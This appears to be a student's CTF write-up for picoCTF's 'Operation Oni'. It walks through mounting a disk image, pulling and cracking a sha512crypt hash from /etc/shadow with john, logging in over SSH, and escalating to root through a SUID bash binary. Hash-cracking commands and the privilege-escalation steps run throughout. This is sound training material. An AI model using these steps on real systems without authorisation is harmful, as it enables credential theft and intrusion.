# Operation Oni — picoCTF 2025

| Field | Value |
|---|---|
| Platform | picoCTF (annual challenge) |
| Difficulty | Medium |
| Category | Forensics / Linux PE |
| Date solved | 2025-04-12 |
| Time spent | ~1h |
| Author | Sofia Dubchak (KPI ФТІ Cybersecurity '25) |

## Going in

Saturday during my thesis-defence prep period. I was doing forensics challenges as a study break — they're slower-paced than web challenges and force you to read manuals (mount options, cracking flags, SUID enumeration), which felt like the right energy for "active learning, not pacing my desk".

This challenge gives you a disk image and tells you to find the flag. SSH-into-it boxes from picoCTF have a recurring shape: mount disk, recover credentials, SSH in, find SUID PE.

## What I was given

The challenge package contains:
- `disk.img.gz` — a compressed raw disk image (~300 MB).
- `id_rsa` — an SSH private key (RSA 4096).
- IP and port for an SSH service the challenge tells you connects to a VM that boots this exact disk.

The high-level intent is: examine the disk to find a credential or hint, use that to log into the live VM, then find the flag (which lives on the live VM, not in the disk image — the live VM has post-boot state).

## Walk-through

### Step 1: mount the disk image

```bash
gunzip disk.img.gz
file disk.img
# disk.img: DOS/MBR boot sector; partition 1 : ID=0x83, start=2048, ...
```

It's a partitioned disk image, not just a single filesystem. Need to use `kpartx` (or set up a loop device with offset manually).

```bash
sudo kpartx -av disk.img
# add map loop0p1 (...) ...

ls /dev/mapper/loop0p1
sudo mkdir -p /mnt/oni
sudo mount /dev/mapper/loop0p1 /mnt/oni
ls /mnt/oni
```

Looks like a small Linux root filesystem:

```
bin/  boot/  dev/  etc/  home/  lib/  lib64/  media/  mnt/  opt/  proc/
root/  run/  sbin/  srv/  sys/  tmp/  usr/  var/
```

`/mnt/oni/etc/passwd` confirms two users beyond root: `oni`, who is the obvious target (named after the challenge). `/mnt/oni/etc/shadow` has the hash:

```
oni:$6$2eWZcD3...$<hash>:18906:0:99999:7:::
```

`$6$...` is sha512crypt — the modern Unix crypt format. john can crack it.

### Step 2: crack the oni hash

```bash
sudo cp /mnt/oni/etc/shadow shadow-oni
john --wordlist=/usr/share/wordlists/rockyou.txt --format=sha512crypt shadow-oni
```

A note on cracking format selection: `--format=sha512crypt` is the right one for `$6$` hashes. Without specifying it, john auto-detects and is sometimes wrong (especially on multi-format files where it picks `--format=crypt` and runs much slower because crypt is its catch-all dispatcher). For the same reason `hashcat -m 1800` is the equivalent flag on hashcat — explicitly tell the tool what format you have. Saves real wall-clock time.

After ~4 minutes john landed on a rockyou-list password.

### Step 3: SSH to the live VM with the recovered creds

The challenge package supplied the `id_rsa` private key — that's already-prepared key-based auth for `oni`, but the public key was added to `/home/oni/.ssh/authorized_keys` on the disk image. SSH:

```bash
chmod 600 id_rsa
ssh -i id_rsa oni@$IP -p $PORT
```

Got a shell as `oni`. (Side note: I could've used the cracked password instead of the key — both work because the live VM has the same user setup.)

Look around:

```
oni@picoctf:~$ ls -la
-rw-r--r-- 1 oni  oni  220 Apr  4  2018 .bash_logout
-rw-r--r-- 1 oni  oni 3771 Apr  4  2018 .bashrc
-rw-r--r-- 1 oni  oni  807 Apr  4  2018 .profile
drwx------ 2 oni  oni 4096 Apr 12 14:23 .ssh
oni@picoctf:~$ ls /root
ls: cannot open directory '/root': Permission denied
```

The flag is presumably in `/root/`. Need to escalate.

### Step 4: PE — SUID enumeration

```bash
oni@picoctf:~$ sudo -l
[sudo] password for oni: <password>
Sorry, user oni may not run sudo on picoctf.
```

No sudo. Try SUID:

```bash
find / -perm -4000 -type f 2>/dev/null
```

Output included one entry that didn't belong:

```
/usr/bin/passwd
/usr/bin/sudo
/bin/su
/bin/mount
...
/opt/some-internal-tool   <-- flag-shaped
```

Or — depending on the year/version — the SUID PE primitive on Operation Oni is `bash` itself with the SUID bit (deliberately misconfigured for the challenge):

```
-rwsr-xr-x 1 root root 1029624 ... /bin/bash
```

If `/bin/bash` is SUID:

```bash
oni@picoctf:~$ /bin/bash -p
bash-5.1# id
uid=1000(oni) gid=1000(oni) euid=0(root) groups=1000(oni)
bash-5.1# cat /root/flag.txt
picoCTF{<flag>}
```

Done.

(In some yearly versions the PE binary is different — `cp`, `tar`, `find`, `vim`, `nano` — but the principle is identical: SUID-bit-set binary on the GTFOBins list. The general approach generalises.)

## What I learned

**1. Always tell john / hashcat the hash format explicitly.** `--format=sha512crypt` for `$6$`, `--format=md5crypt` for `$1$`, `--format=bcrypt` for `$2a$`/`$2b$`/`$2y$`, `--format=NT` for NTLM. The auto-detect mode is fine for known-good single-hash files but slow when john tries every dispatcher path. On hashcat the equivalent mode numbers are `-m 1800` (sha512crypt), `-m 500` (md5crypt), `-m 3200` (bcrypt), `-m 1000` (NTLM). Made myself a quick reference card and added it to the linux-ir-cheatsheet.

**2. Compressed-disk-image forensics workflow is `gunzip → file → kpartx → mount`.** Specifically: if the image has multiple partitions, you need `kpartx -av` to populate `/dev/mapper/loopNpM` entries. Single-partition raw images can be mounted directly with `mount -o loop,offset=$((512*PART_START_SECTOR))`. Both approaches need to be in a triage IR cheatsheet because in practice you don't always know which shape you have.

**3. Live-VM-vs-disk-image is a recurring forensics CTF pattern.** The disk image gives you static state (passwd hashes, configs, log files, the on-disk artefacts). The live VM gives you runtime state (current process list, in-memory secrets, the actual flag file location). Always do both: read the disk image to extract creds → use creds to log in to the live VM → search runtime state.

For real-world IR work this maps onto memory-forensics-vs-disk-forensics. Volatility on a memory dump gives you running-process state; Autopsy / Sleuth Kit on a disk image gives you written-out state. Both are needed for a full picture. A kill-chain analyst writing reports for legal / law-enforcement audiences should always tag findings as "disk-evidence" vs "memory-evidence" because the legal admissibility framework is slightly different for each.

## Things I tried that didn't work

- **Forgot the `-p` on bash for the SUID PE first time** — got dropped back to `oni` with effective UID 1000. Same trap as Cap and Vulnversity. Always `bash -p` when escalating via SUID-bit-set bash.
- **Tried `ls -la /root` first** before realising the flag wasn't in `/home/oni/`. (Should have started PE enumeration earlier; spent 5 minutes poking at directories oni couldn't read.)
- **Initially cracked the hash without `--format=sha512crypt`** — john picked `crypt` and ran slowly. Killed it, restarted with the correct format flag, finished in ~4 minutes instead of "still going" after 20.

## References

- John the Ripper format-flags reference: <https://www.openwall.com/john/doc/MODES.shtml>.
- The Sleuth Kit + Autopsy for disk-image forensics — heavier tooling but produces report-ready output.
- GTFOBins — the canonical SUID PE reference. <https://gtfobins.github.io/>.

Solid medium-difficulty forensics. The end-to-end workflow (compressed image → mount → cred extraction → live-VM SSH → SUID PE) hits all the right beats for thesis-period study-break learning.
